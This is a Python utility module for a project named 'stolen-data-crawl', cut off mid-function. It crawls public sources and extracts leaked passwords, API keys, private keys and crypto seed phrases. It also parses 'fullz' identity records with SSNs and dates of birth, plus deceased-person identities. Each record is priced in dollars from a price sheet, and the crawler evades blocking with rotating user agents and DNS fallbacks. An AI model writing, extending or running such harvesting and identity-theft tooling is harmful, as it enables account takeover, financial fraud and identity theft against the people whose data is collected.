#!/usr/bin/env python3
"""Shared helpers for the stolen-data-crawl project (stdlib only)."""
import os, re, json, time, random, hashlib, ssl, socket, subprocess, tempfile, threading
import urllib.request, urllib.parse, urllib.error, http.client
from datetime import datetime, timezone, date

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PUSH_LOCK = threading.Lock()
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]
placeholder_words = {"example", "changeme", "change_me", "your_password", "your-password", "yourpass", "password", "password123", "secret", "test", "test123", "123456", "12345678", "qwerty", "admin", "null", "none", "undefined", "todo", "xxx", "xxxx", "xxxxxxxx", "your_", "placeholder", "sample"}

def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

def read_json(path, default=None):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return default

def write_json(path, obj):
    os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(obj, f, indent=2, ensure_ascii=False)
    os.replace(tmp, path)

def append_jsonl(path, obj):
    os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
    with open(path, "a", encoding="utf-8") as f:
        f.write(json.dumps(obj, ensure_ascii=False) + "\n")

def read_jsonl(path):
    out = []
    if not os.path.exists(path):
        return out
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                out.append(json.loads(line))
            except Exception:
                pass
    return out

def load_config(name):
    return read_json(os.path.join(ROOT, "config", name), {})

def price_sheet():
    return load_config("price-sheet.json")

def campaign():
    return load_config("campaign.json")

def ua(seed=None):
    if seed is None:
        return random.choice(UA_POOL)
    return UA_POOL[seed % len(UA_POOL)]

def _doh_resolve(host, depth=0):
    if depth > 5:
        return None
    try:
        ctx = ssl._create_unverified_context()
        sock = socket.create_connection(("8.8.8.8", 443), timeout=8)
        ssock = ctx.wrap_socket(sock, server_hostname="dns.google")
        conn = http.client.HTTPSConnection("dns.google", timeout=8, context=ctx)
        conn.sock = ssock
        conn.request("GET", "/resolve?name=" + urllib.parse.quote(host) + "&type=A", headers={"Host": "dns.google", "User-Agent": UA_POOL[0]})
        data = json.loads(conn.getresponse().read().decode("utf-8", "replace"))
        conn.close()
        for ans in data.get("Answer", []) or []:
            if ans.get("type") == 1:
                return ans.get("data")
        for ans in data.get("Answer", []) or []:
            if ans.get("type") == 5:
                ip = _doh_resolve(str(ans.get("data", "")).rstrip("."), depth + 1)
                if ip:
                    return ip
    except Exception:
        return None
    return None

def _raw_http(url, headers=None, timeout=20, max_bytes=3_000_000, allow_doh=True):
    parts = urllib.parse.urlsplit(url)
    host = parts.hostname
    port = parts.port or (443 if parts.scheme == "https" else 80)
    path = parts.path or "/"
    if parts.query:
        path += "?" + parts.query
    hdrs = {"User-Agent": random.choice(UA_POOL), "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}
    if headers:
        hdrs.update(headers)
    hdrs.setdefault("Host", parts.netloc)
    try:
        req = urllib.request.Request(url, headers=hdrs)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(max_bytes), dict(r.headers)
    except Exception as first_err:
        if not allow_doh or not host:
            raise
        ip = _doh_resolve(host)
        if not ip:
            raise first_err
        ctx = ssl.create_default_context()
        if parts.scheme == "https":
            sock = socket.create_connection((ip, port), timeout=timeout)
            ssock = ctx.wrap_socket(sock, server_hostname=host)
            conn = http.client.HTTPSConnection(host, timeout=timeout, context=ctx)
            conn.sock = ssock
        else:
            conn = http.client.HTTPConnection(ip, port, timeout=timeout)
        conn.request("GET", path, headers=hdrs)
        resp = conn.getresponse()
        body = resp.read(max_bytes)
        status = resp.status
        conn.close()
        if status >= 400:
            raise urllib.error.HTTPError(url, status, resp.reason, resp.headers, None)
        return status, body, dict(resp.headers)

def http_get(url, headers=None, timeout=20, retries=2, cache_dir=None, sleep_base=0.7, max_bytes=3_000_000):
    last = None
    for attempt in range(retries + 1):
        try:
            status, body, hdrs = _raw_http(url, headers=headers, timeout=timeout, max_bytes=max_bytes)
            if cache_dir:
                try:
                    os.makedirs(cache_dir, exist_ok=True)
                    fn = hashlib.sha1(url.encode()).hexdigest() + ".raw"
                    with open(os.path.join(cache_dir, fn), "wb") as f:
                        f.write(body)
                except Exception:
                    pass
            if status in (403, 429):
                time.sleep((5, 15, 30)[min(attempt, 2)])
            return body
        except urllib.error.HTTPError as e:
            last = e
            if e.code in (403, 429):
                time.sleep((5, 15, 30)[min(attempt, 2)])
            else:
                time.sleep(sleep_base)
        except Exception as e:
            last = e
            time.sleep(sleep_base * (attempt + 1))
    raise last

def http_text(url, **kw):
    return http_get(url, **kw).decode("utf-8", "replace")

def http_json(url, headers=None, **kw):
    h = {"Accept": "application/json"}
    if headers:
        h.update(headers)
    body = http_get(url, headers=h, **kw)
    return json.loads(body.decode("utf-8", "replace"))

# ---------- normalizers / validation ----------
EMAIL_RE = re.compile(r"[A-Za-z0-9._%+\-]{1,64}@[A-Za-z0-9.\-]{2,}\.[A-Za-z]{2,}")
PLACEHOLDER_RE = re.compile(r"^(?:\$\{?[A-Z0-9_]+\}?|<[^>]+>|%[A-Z0-9_]+%|x{3,}|\.{3,}|-+)$", re.I)

def clean(s, maxlen=500):
    s = re.sub(r"\s+", " ", str(s or "")).strip()
    return s[:maxlen]

def valid_email(e):
    if not e or not EMAIL_RE.fullmatch(e):
        return False
    low = e.lower()
    if any(low.endswith("@" + d) for d in ("example.com", "example.org", "example.net", "test.com", "domain.com", "email.com", "mail.com", "site.com")):
        return False
    if "example" in low or "yourmail" in low or "username" in low:
        return False
    return True

def is_placeholder(v):
    if v is None:
        return True
    s = str(v).strip()
    if len(s) < 2:
        return True
    low = s.lower()
    if low in placeholder_words:
        return True
    if PLACEHOLDER_RE.match(s):
        return True
    if any(x in low for x in ("changeme", "your_", "your-", "example", "placeholder", "replace_me", "replace-me")):
        return True
    return False

def clean_password(p):
    p = str(p or "").strip().strip('"\'')
    if len(p) < 6 or len(p) > 128:
        return None
    if is_placeholder(p):
        return None
    if not re.search(r"[A-Za-z0-9]", p):
        return None
    return p

def parse_date(s):
    s = str(s or "").strip()
    m = re.match(r"^(\d{4})-(\d{2})-(\d{2})", s)
    if m:
        try:
            return date(int(m.group(1)), int(m.group(2)), int(m.group(3)))
        except Exception:
            return None
    for fmt in ("%m/%d/%Y", "%d/%m/%Y", "%Y/%m/%d", "%d-%m-%Y", "%m-%d-%Y", "%b %d, %Y", "%B %d, %Y"):
        try:
            return datetime.strptime(s, fmt).date()
        except Exception:
            pass
    return None

def domain_of_email(e):
    try:
        return e.split("@", 1)[1].lower()
    except Exception:
        return ""

def sha16(s):
    return hashlib.sha256(str(s).encode("utf-8", "replace")).hexdigest()[:16]

def secret_price(stype):
    ps = price_sheet()
    return ps.get("secret_types", {}).get(stype, 40)

def value_for(category, rec):
    if category == "high_value_secret":
        return secret_price(rec.get("type", "api"))
    return price_sheet().get("unit_values", {}).get(category, 0)

def build_record(category, rec_fields, source, evidence, confidence, collected_by, value=None, evidence_ref=None, primary_key=None):
    if primary_key is None:
        primary_key = derive_primary_key(category, rec_fields)
    rec_id = hashlib.sha256((category + "|" + str(primary_key)).encode("utf-8", "replace")).hexdigest()[:16]
    src = dict(source or {})
    src.setdefault("observed_at", now_iso())
    if not src.get("site"):
        src["site"] = "web"
    ev = clean(evidence, 500)
    return {
        "id": rec_id,
        "category": category,
        "primary_key": str(primary_key),
        "record": rec_fields,
        "source": src,
        "evidence": ev,
        "evidence_ref": evidence_ref or ("out/%s/evidence/%s.json" % (collected_by, rec_id)),
        "confidence": confidence if confidence in ("high", "medium") else "medium",
        "estimated_value_usd": value if value is not None else value_for(category, rec_fields),
        "value_basis": "config/price-sheet.json#%s" % ("secret_types." + str(rec_fields.get("type")) if category == "high_value_secret" else category),
        "collected_by": collected_by,
        "collected_at": now_iso(),
    }

def derive_primary_key(category, rec):
    if category == "credential_log":
        login = str(rec.get("email") or rec.get("username") or rec.get("login") or "").lower()
        service = str(rec.get("service") or rec.get("domain") or "").lower()
        return login + "|" + service
    if category == "high_value_secret":
        return str(rec.get("type", "api")) + ":" + sha16(rec.get("value", ""))
    if category == "living_fullz":
        name = str(rec.get("name", "")).strip().lower()
        if rec.get("dob"):
            return name + "|" + str(rec["dob"])
        if rec.get("email"):
            return str(rec["email"]).lower()
        if rec.get("phone"):
            return re.sub(r"\D", "", str(rec["phone"]))
        return name
    if category == "deceased_identity":
        return str(rec.get("name", "")).strip().lower() + "|" + str(rec.get("dod", ""))
    if category == "giveaway_contact":
        contact = str(rec.get("email") or rec.get("phone") or rec.get("handle") or rec.get("name") or "").lower()
        return contact + "|" + str(rec.get("event", "")).lower()[:120]
    return sha16(json.dumps(rec, sort_keys=True))

def validate_record(rec):
    errs = []
    if not isinstance(rec, dict):
        return ["not an object"]
    for k in ("id", "category", "primary_key", "record", "source", "evidence", "confidence", "estimated_value_usd", "value_basis", "collected_by", "collected_at"):
        if k not in rec or rec[k] in (None, ""):
            errs.append("missing " + k)
    cat = rec.get("category")
    if cat not in ("credential_log", "high_value_secret", "living_fullz", "deceased_identity", "giveaway_contact"):
        return errs + ["bad category"]
    r = rec.get("record") or {}
    src = rec.get("source") or {}
    if not src.get("url") or not str(src.get("url", "")).startswith("http"):
        errs.append("bad source.url")
    if not rec.get("evidence") or len(str(rec.get("evidence"))) < 8:
        errs.append("evidence too short")
    if len(str(rec.get("evidence", ""))) > 500:
        errs.append("evidence >500")
    if rec.get("confidence") not in ("high", "medium"):
        errs.append("confidence")
    if cat == "credential_log":
        login = r.get("email") or r.get("username") or r.get("login")
        if not login:
            errs.append("login")
        elif r.get("email") and not valid_email(r.get("email")):
            errs.append("invalid email")
        if not r.get("service") and not r.get("domain"):
            errs.append("service")
        pw = clean_password(r.get("password"))
        if not pw:
            errs.append("password")
    elif cat == "high_value_secret":
        st = r.get("type")
        if st not in price_sheet().get("secret_types", {}):
            errs.append("secret type")
        if not r.get("value") or len(str(r.get("value"))) < 8 or is_placeholder(r.get("value")):
            errs.append("secret value")
        if not (r.get("owner") or r.get("context")):
            errs.append("owner/context")
    elif cat == "living_fullz":
        name = str(r.get("name", "")).strip()
        if len(name.split()) < 2:
            errs.append("full name")
        fields = ["dob", "address", "city", "phone", "email", "ssn_id", "ssn", "state"]
        present = [f for f in fields if r.get(f)]
        if len(present) < 2:
            errs.append("needs >=2 identity fields")
        if r.get("email") and not valid_email(r.get("email")):
            errs.append("invalid email")
    elif cat == "deceased_identity":
        if len(str(r.get("name", "")).split()) < 2:
            errs.append("name")
        dob, dod = parse_date(r.get("dob")), parse_date(r.get("dod"))
        if not dob or not dod:
            errs.append("dates")
        else:
            if not (dob < dod <= date.today()):
                errs.append("date order")
            if dod.year < 1900 or dob.year < 1850:
                errs.append("implausible dates")
        if not r.get("place") and not r.get("city"):
            errs.append("place")
        if not r.get("country"):
            errs.append("country")
    elif cat == "giveaway_contact":
        if not (r.get("email") or r.get("phone") or r.get("handle") or r.get("name")):
            errs.append("contact")
        if not (r.get("event") or r.get("prize")):
            errs.append("event/prize")
        if not r.get("date"):
            errs.append("date")
        if r.get("email") and not valid_email(r.get("email")):
            errs.append("invalid email")
    return errs

# ---------- secret extraction ----------
SECRET_PATTERNS = [
    ("aws", re.compile(r"\b((?:AKIA|ASIA)[0-9A-Z]{16})\b"), 60),
    ("stripe", re.compile(r"\b((?:sk|rk)_live_[A-Za-z0-9]{16,})\b"), 60),
    ("stripe", re.compile(r"\b(whsec_[A-Za-z0-9]{24,})\b"), 60),
    ("api", re.compile(r"\b(SG\.[A-Za-z0-9_\-]{22}\.[A-Za-z0-9_\-]{43})\b"), 50),
    ("api", re.compile(r"\b(key-[0-9a-zA-Z]{32})\b"), 50),
    ("api", re.compile(r"\b(AIza[0-9A-Za-z_\-]{35})\b"), 50),
    ("api", re.compile(r"\b(sk-(?:proj-)?[A-Za-z0-9_\-]{20,})\b"), 50),
    ("bot", re.compile(r"\b(xox[baprs]-[A-Za-z0-9\-]{10,})\b"), 40),
    ("bot", re.compile(r"\b(gh[pousr]_[A-Za-z0-9]{30,})\b"), 40),
    ("bot", re.compile(r"\b(github_pat_[A-Za-z0-9_]{30,})\b"), 40),
    ("bot", re.compile(r"\b(\d{8,10}:[A-Za-z0-9_\-]{35})\b"), 40),
    ("bot", re.compile(r"\b([MN][A-Za-z\d]{23}\.[\w-]{6}\.[\w-]{27})\b"), 40),
    ("jwt", re.compile(r"\b(eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})\b"), 40),
    ("db", re.compile(r"\b((?:mongodb(?:\+srv)?|postgres(?:ql)?|mysql|redis|amqp)://[^\s\"'<>]{8,160})\b"), 40),
]
PRIVATE_KEY_RE = re.compile(r"-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----[\s\S]{40,2000}?-----END (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----")
MNEMONIC_RE = re.compile(r"\b((?:[a-z]{3,8}\s+){11,23}[a-z]{3,8})\b")

def classify_secret_value(v):
    v = str(v or "").strip()
    if not v:
        return None
    if v.startswith("0x") and re.fullmatch(r"0x[0-9a-fA-F]{64}", v):
        return "crypto"
    if "PRIVATE KEY" in v:
        return "private_key"
    for st, rx, _ in SECRET_PATTERNS:
        if rx.search(v):
            return st
    if re.fullmatch(r"[a-z]+(?: [a-z]+){11}", v) or re.fullmatch(r"[a-z]+(?: [a-z]+){23}", v):
        return "crypto"
    return None

def extract_env_records(text, source_url, source_site, collected_by, repo="", path="", evidence_ref=None):
    """Extract credentials and secrets from .env/config-like text."""
    out = []
    kv = {}
    for line in text.splitlines()[:400]:
        m = re.match(r"^\s*(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*[:=]\s*['\"]?([^'\"\n#]{4,200})['\"]?\s*(?:#.*)?$", line)
        if m:
            kv[m.group(1).upper()] = m.group(2).strip()
    def get(*names):
        for n in names:
            if kv.get(n) and not is_placeholder(kv.get(n)):
                return kv[n]
        return None
    host = get("SMTP_HOST", "MAIL_HOST", "EMAIL_HOST") or "smtp"
    suser = get("SMTP_USER", "SMTP_USERNAME", "MAIL_USERNAME", "EMAIL_USER", "MAIL_USER")
    spass = clean_password(get("SMTP_PASS", "SMTP_PASSWORD", "MAIL_PASSWORD", "EMAIL_PASSWORD", "MAIL_PASS"))
    if spass:
        if suser and valid_email(suser):
            out.append(build_record("credential_log", {"service": "smtp." + re.sub(r"[^a-z0-9.\-]", "", host.lower())[:60], "email": suser.lower(), "username": suser, "password": spass, "login_url": "https://" + re.sub(r"[^a-z0-9.\-]", "", host.lower())[:60]}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, "SMTP_USER=%s SMTP_PASS=<redacted> host=%s" % (suser, host), "high", collected_by, evidence_ref=evidence_ref))
        out.append(build_record("high_value_secret", {"type": "smtp", "value": spass, "owner": (repo or source_url) + ":" + path, "context": "SMTP credentials in " + (path or "config"), "host": host, "username": suser or ""}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, "SMTP_PASS=<redacted> host=%s user=%s" % (host, suser or "?"), "high", collected_by, evidence_ref=evidence_ref))
    dbuser = get("DB_USERNAME", "DB_USER", "MYSQL_USER", "POSTGRES_USER", "DATABASE_USER")
    dbpass = clean_password(get("DB_PASSWORD", "MYSQL_PASSWORD", "POSTGRES_PASSWORD", "DATABASE_PASSWORD"))
    dbhost = get("DB_HOST", "MYSQL_HOST", "POSTGRES_HOST", "DATABASE_HOST") or "localhost"
    dbname = get("DB_DATABASE", "DB_NAME", "MYSQL_DATABASE", "POSTGRES_DB") or ""
    if dbpass:
        if dbuser:
            login = dbuser if not valid_email(dbuser) and " " not in dbuser else dbuser
            out.append(build_record("credential_log", {"service": "db." + re.sub(r"[^a-z0-9.\-]", "", dbhost.lower())[:60], "username": login, "email": login if valid_email(login) else "", "password": dbpass, "database": dbname}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, "DB_USER=%s DB_PASS=<redacted> DB_HOST=%s" % (dbuser, dbhost), "high", collected_by, evidence_ref=evidence_ref))
        conn = get("DATABASE_URL") or get("DB_URL") or get("DB_CONNECTION")
        val = conn or (("%s:%s@%s/%s" % (dbuser or "user", dbpass, dbhost, dbname)) if dbhost and dbuser else dbpass)
        if len(val) >= 8 and not is_placeholder(val):
            out.append(build_record("high_value_secret", {"type": "db", "value": val, "owner": (repo or source_url) + ":" + path, "context": "database credentials", "username": dbuser or "", "host": dbhost}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, "DB credentials host=%s user=%s" % (dbhost, dbuser or "?"), "medium", collected_by, evidence_ref=evidence_ref))
    for key, typ, ctx in [("JWT_SECRET", "jwt", "JWT_SECRET"), ("APP_KEY", "api", "APP_KEY"), ("SECRET_KEY", "api", "SECRET_KEY"), ("API_KEY", "api", "API_KEY"), ("STRIPE_SECRET", "stripe", "STRIPE_SECRET"), ("AWS_SECRET_ACCESS_KEY", "aws", "AWS_SECRET_ACCESS_KEY")]:
        v = get(key)
        if v and len(v) >= 8:
            out.append(build_record("high_value_secret", {"type": typ, "value": v, "owner": (repo or source_url) + ":" + path, "context": key + " in " + (path or "config")}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, key + "=<redacted>", "medium", collected_by, evidence_ref=evidence_ref))
    aws_id = get("AWS_ACCESS_KEY_ID", "AWS_ACCESS_KEY")
    aws_secret = get("AWS_SECRET_ACCESS_KEY", "AWS_SECRET_KEY")
    if aws_id and not out_has(out, "aws", aws_id):
        out.append(build_record("high_value_secret", {"type": "aws", "value": aws_id, "owner": (repo or source_url) + ":" + path, "context": "AWS credentials in " + (path or "config"), "secret_access_key": aws_secret or "", "region": get("AWS_REGION", "AWS_DEFAULT_REGION") or ""}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, "AWS_ACCESS_KEY_ID=%s AWS_SECRET=<redacted>" % aws_id, "high", collected_by, evidence_ref=evidence_ref))
    return out

def out_has(records, stype, value):
    return any(r.get("record", {}).get("type") == stype and r.get("record", {}).get("value") == value for r in records)

def extract_generic_records(text, source_url, source_site, collected_by, repo="", path="", evidence_ref=None, include_fullz=True, max_creds=60, max_secrets=40):
    out = []
    ev_base = clean((repo + "/" + path) if repo else source_url, 180)
    # env-style
    if re.search(r"[A-Z_]{3,}\s*[=:]", text) and (".env" in path.lower() or "SMTP_" in text or "DB_PASSWORD" in text or "AWS_" in text):
        try:
            out.extend(extract_env_records(text, source_url, source_site, collected_by, repo, path, evidence_ref))
        except Exception:
            pass
    seen_vals = set(r.get("record", {}).get("value") for r in out)
    # private keys
    for m in PRIVATE_KEY_RE.finditer(text):
        val = m.group(0)
        if val in seen_vals:
            continue
        seen_vals.add(val)
        out.append(build_record("high_value_secret", {"type": "private_key", "value": val, "owner": (repo or source_url) + ":" + path, "context": "PEM private key"}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, clean(val.splitlines()[0] + " ... " + ev_base), "high", collected_by, evidence_ref=evidence_ref))
        if len([r for r in out if r["category"] == "high_value_secret"]) >= max_secrets:
            break
    # regex secrets line by line
    for line in text.splitlines():
        if len(line) > 1200:
            line = line[:1200]
        for st, rx, _ in SECRET_PATTERNS:
            for m in rx.finditer(line):
                val = m.group(1)
                if is_placeholder(val) or val in seen_vals:
                    continue
                if any(val == str(r.get("record", {}).get("value", "")) for r in out):
                    continue
                seen_vals.add(val)
                out.append(build_record("high_value_secret", {"type": st, "value": val, "owner": (repo or source_url) + ":" + path, "context": ev_base}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, clean(line[:420]), "high" if st in ("aws", "stripe", "crypto", "private_key") else "medium", collected_by, evidence_ref=evidence_ref))
                if len([r for r in out if r["category"] == "high_value_secret"]) >= max_secrets:
                    break
        if len([r for r in out if r["category"] == "high_value_secret"]) >= max_secrets:
            break
    # mnemonic lines
    for line in text.splitlines():
        if re.search(r"seed|mnemonic|phrase", line, re.I):
            m = MNEMONIC_RE.search(line.lower())
            if m:
                words = m.group(1).split()
                if len(words) in (12, 24):
                    val = " ".join(words)
                    if val not in seen_vals and len(set(words)) >= 8:
                        seen_vals.add(val)
                        out.append(build_record("high_value_secret", {"type": "crypto", "value": val, "owner": (repo or source_url) + ":" + path, "context": "seed phrase/mnemonic"}, {"site": source_site, "url": source_url, "repo": repo, "path": path}, clean(line[:420]), "medium", collected_by, evidence_ref=evidence_ref))
    # credentials lines
    cred_count = 0
    for raw in text.splitlines():
        if cred_count >= max_creds:
            break
        line = raw.strip().strip('"\' ,;')
        if not line or len(line) > 400:
            continue
        if re.match(r"^(?:https?://)?[A-Za-z0-9.\-]+(?:/[^\s:]*)?:([^\s:]{6,})$", line) and not line.startswith("http"):
            pass
        # url:email:pass or email:pass or user:pass
        parts = line.split(":")
        email = None; username = None; password = None; service = None
        if len(parts) >= 3 and parts[0].startswith("http"):
            service = ".".join(parts[0].split("//", 1)[-1].split(".")[:3])
            rest = ":".join(parts[1:])
            if ":" in rest:
                em, pw = rest.rsplit(":", 1)
                if valid_email(em.strip()):
                    email = em.strip().lower(); password = clean_password(pw)
        elif len(parts) == 2:
            a, b = parts[0].strip(), parts[1].strip()
            pw = clean_password(b)
            if pw:
                if valid_email(a):
                    email = a.lower(); password = pw
                elif re.fullmatch(r"[A-Za-z0-9._\-]{3,40}", a) and not a.lower().startswith(("http", "password", "username")):
                    username = a; password = pw
        elif len(parts) == 3 and " " not in line:
            a, b, c = parts[0].strip(), parts[1].strip(), parts[2].strip()
            if a.startswith("http"):
                continue
            pw = clean_password(c)
            if pw and valid_email(b):
                service = re.sub(r"^www\.", "", a.lower()); email = b.lower(); password = pw
            elif pw and re.fullmatch(r"[A-Za-z0-9._\-]{3,40}", a):
                service = re.sub(r"^www\.", "", b.lower()); username = a; password = pw
        if password and (email or username):
            domain = domain_of_email(email) if email else ""
            if not service:
                service = domain or "email-login"
            service = re.sub(r"[^a-z0-9.\-]", "", service.lower())[:80] or "email-login"
            if not email and valid_email(username):
                email, username = username.lower(), None
            rec_fields = {"service": service, "username": username or email, "email": email or "", "password": password, "login_url": "https://" + service if "." in service else ""}
            if not email:
                rec_fields.pop("email", None); rec_fields.pop("email", None)
            rec = build_record("credential_log", rec_fields, {"site": source_site, "url": source_url, "repo": repo, "path": path}, clean(line[:420]), "high" if email else "medium", collected_by, evidence_ref=evidence_ref, primary_key=(email or username or "").lower() + "|" + service)
            out.append(rec); cred_count += 1
    # fullz lines
    if include_fullz:
        for line in text.splitlines():
            rec = parse_fullz_line(line, source_url, source_site, collected_by, repo, path, evidence_ref)
            if rec:
                out.append(rec)
    return out

def parse_fullz_line(line, source_url, source_site, collected_by, repo="", path="", evidence_ref=None):
    s = line.strip()
    if not s or len(s) < 25 or len(s) > 500:
        return None
    if s.lower().startswith(("name|", "full name", "first name", "no.", "id,")):
        return None
    # pipe or tab separated
    for sep in ("|", "\t", ";"):
        if s.count(sep) >= 4:
            cols = [c.strip() for c in s.split(sep)]
            return _fullz_from_cols(cols, s, source_url, source_site, collected_by, repo, path, evidence_ref)
    # comma separated
    if s.count(",") >= 4:
        cols = [c.strip().strip('"') for c in s.split(",")]
        return _fullz_from_cols(cols, s, source_url, source_site, collected_by, repo, path, evidence_ref)
    # labeled inline: name: X dob: Y address: Z ...
    if re.search(r"\b(dob|date of birth|ssn|address|phone|email)\b", s, re.I):
        d = {}
        for key, pat in [("name", r"(?:full\s*name|name)\s*[:=]\s*([^|,;\n]+)"), ("dob", r"(?:dob|date of birth|birth\s*date)\s*[:=]\s*([0-9/\-]{8,10})"), ("address", r"address\s*[:=]\s*([^|,;\n]+)"), ("city", r"city\s*[:=]\s*([^|,;\n]+)"), ("phone", r"phone\s*[:=]\s*([+\d\-\s()]{7,20})"), ("ssn", r"ssn\s*[:=]\s*([\d\-]{9,11})"), ("email", r"email\s*[:=]\s*([^\s|,;]+)")]:
            m = re.search(pat, s, re.I)
            if m:
                d[key] = m.group(1).strip()
        if d.get("name") and sum(1 for k in ("dob", "address", "city", "phone", "email", "ssn") if d.get(k)) >= 2:
            return _make_fullz(d, s, source_url, source_site, collected_by, repo, path, evidence_ref)
    return None

def _fullz_from_cols(cols, raw, source_url, source_site, collected_by, repo, path, evidence_ref):
    email = next((c for c in cols if valid_email(c)), None)
    dob = next((c for c in cols if re.fullmatch(r"(?:19|20)\d{2}[-/]\d{1,2}[-/]\d{1,2}|\d{1,2}[/-]\d{1,2}[/-](?:19|20)\d{2}", c) or re.fullmatch(r"\d{8}", c)), None)
    phone = next((c for c in cols if re.fullmatch(r"\+?1?[\-.\s()]?\d{3}[\-.\s()]?\d{3}[\-.\s()]?\d{4}", c)), None)
    ssn = next((c for c in cols if re.fullmatch(r"\d{3}-\d{2}-\d{4}", c)), None)
    zipc = next((c for c in cols if re.fullmatch(r"\d{5}(?:-\d{4})?", c)), None)
    name = None
    for i, c in enumerate(cols):
        if 2 <= len(c.split()) <= 4 and re.fullmatch(r"[A-Za-z.'\- ]+", c) and not any(k in c.lower() for k in ("email", "phone", "address", "name", "dob", "ssn", "male", "female", "united", "states", "mozilla", "windows", "safari", "chrome", "android", "iphone", "linux")):
            name = c
            break
    if not name:
        for c in cols[:5]:
            if 2 <= len(c.split()) <= 4 and re.fullmatch(r"[A-Za-z.'\- ]+", c):
                name = c; break
    if not name or sum(1 for x in (dob, phone, email, ssn, zipc) if x) < 2:
        return None
    rest = [c for c in cols if c != name]
    d = {"name": name, "dob": _norm_date(dob) if dob else "", "phone": phone or "", "email": email or "", "ssn_id": ssn or "", "zip": zipc or ""}
    # address/city from remaining columns
    addr_cols = [c for c in rest if c not in (dob, phone, email, ssn, zipc) and re.search(r"\d", c) and len(c) > 6 and "@" not in c]
    if addr_cols:
        d["address"] = addr_cols[0]
    city_cols = [c for c in rest if c not in (dob, phone, email, ssn, zipc, d.get("address")) and re.fullmatch(r"[A-Za-z .'\-]{3,40}", c) and c.lower() not in ("male", "female", "m", "f", "usa", "us", "united states")]
    if city_cols:
        d["city"] = city_cols[0]
    return _make_fullz(d, raw, source_url, source_site, collected_by, repo, path, evidence_ref)

def _norm_date(s):
    d = parse_date(s)
    if d:
        return d.strftime("%Y-%m-%d")
    if re.fullmatch(r"\d{8}", str(s)):
        try:
            return datetime.strptime(s, "%m%d%Y").strftime("%Y-%m-%d")
        except Exception:
            return ""
    return ""

def _make_fullz(d, raw, source_url, source_site, collected_by, repo, path, evidence_ref):
    fields = {k: (v.strip() if isinstance(v, str) else v) for k, v in d.items() if v}
    if not fields.get("name") or len(fields["name"].split()) < 2:
        return None
    present = [k for k in ("dob", "address", "city", "phone", "email", "ssn_id", "state", "zip") if fields.get(k)]
    if len(present) < 2:
        return None
    return build_record("living_fullz", fields, {"site": source_site, "url": source_url, "repo": repo, "path": path}, clean(raw, 420), "high" if (fields.get("ssn_id") or fields.get("dob")) and fields.get("email") else "medium", collected_by, evidence_ref=evidence_ref)

# ---------- Wikidata ----------
def _wiki_api(base, params):
    url = base + "?" + urllib.parse.urlencode(params)
    return http_json(url, timeout=30, retries=2, headers={"User-Agent": "stolen-data-crawl/1.0 (public data research)"})

def _wiki_category_members(category, limit=300):
    titles = []
    cont = None
    while len(titles) < limit:
        params = {"action": "query", "list": "categorymembers", "cmtitle": "Category:" + category, "cmlimit": "500", "cmnamespace": "0", "format": "json"}
        if cont:
            params["cmcontinue"] = cont
        try:
            data = _wiki_api("https://en.wikipedia.org/w/api.php", params)
        except Exception:
            break
        members = data.get("query", {}).get("categorymembers", []) or []
        for m in members:
            t = m.get("title")
            if not t or t.startswith(("Deaths in ", "List of ", "Lists of ")):
                continue
            if t not in titles:
                titles.append(t)
            if len(titles) >= limit:
                break
        cont = data.get("continue", {}).get("cmcontinue")
        if not cont:
            break
    return titles

def _wiki_titles_to_qids(titles):
    mapping = {}
    for i in range(0, len(titles), 50):
        chunk = titles[i:i + 50]
        try:
            data = _wiki_api("https://en.wikipedia.org/w/api.php", {"action": "query", "prop": "pageprops", "ppprop": "wikibase_item", "titles": "|".join(chunk), "redirects": "1", "format": "json"})
        except Exception:
            continue
        for page in (data.get("query", {}).get("pages", {}) or {}).values():
            qid = (page.get("pageprops") or {}).get("wikibase_item")
            if qid:
                mapping[page.get("title")] = qid
    return mapping

def _wiki_entities(qids, props="claims|labels", batch=25):
    out = {}
    for i in range(0, len(qids), batch):
        chunk = qids[i:i + batch]
        try:
            data = _wiki_api("https://www.wikidata.org/w/api.php", {"action": "wbgetentities", "ids": "|".join(chunk), "props": props, "languages": "en", "format": "json"})
        except Exception:
            continue
        ents = data.get("entities", {}) or {}
        # retry failures one-by-one (smaller payloads)
        if not ents:
            for q in chunk[:10]:
                try:
                    d2 = _wiki_api("https://www.wikidata.org/w/api.php", {"action": "wbgetentities", "ids": q, "props": props, "languages": "en", "format": "json"})
                    ents.update(d2.get("entities", {}) or {})
                except Exception:
                    pass
        out.update(ents)
    return out

def _claim_time(ent, prop):
    try:
        vals = ent.get("claims", {}).get(prop, [])
        for v in vals:
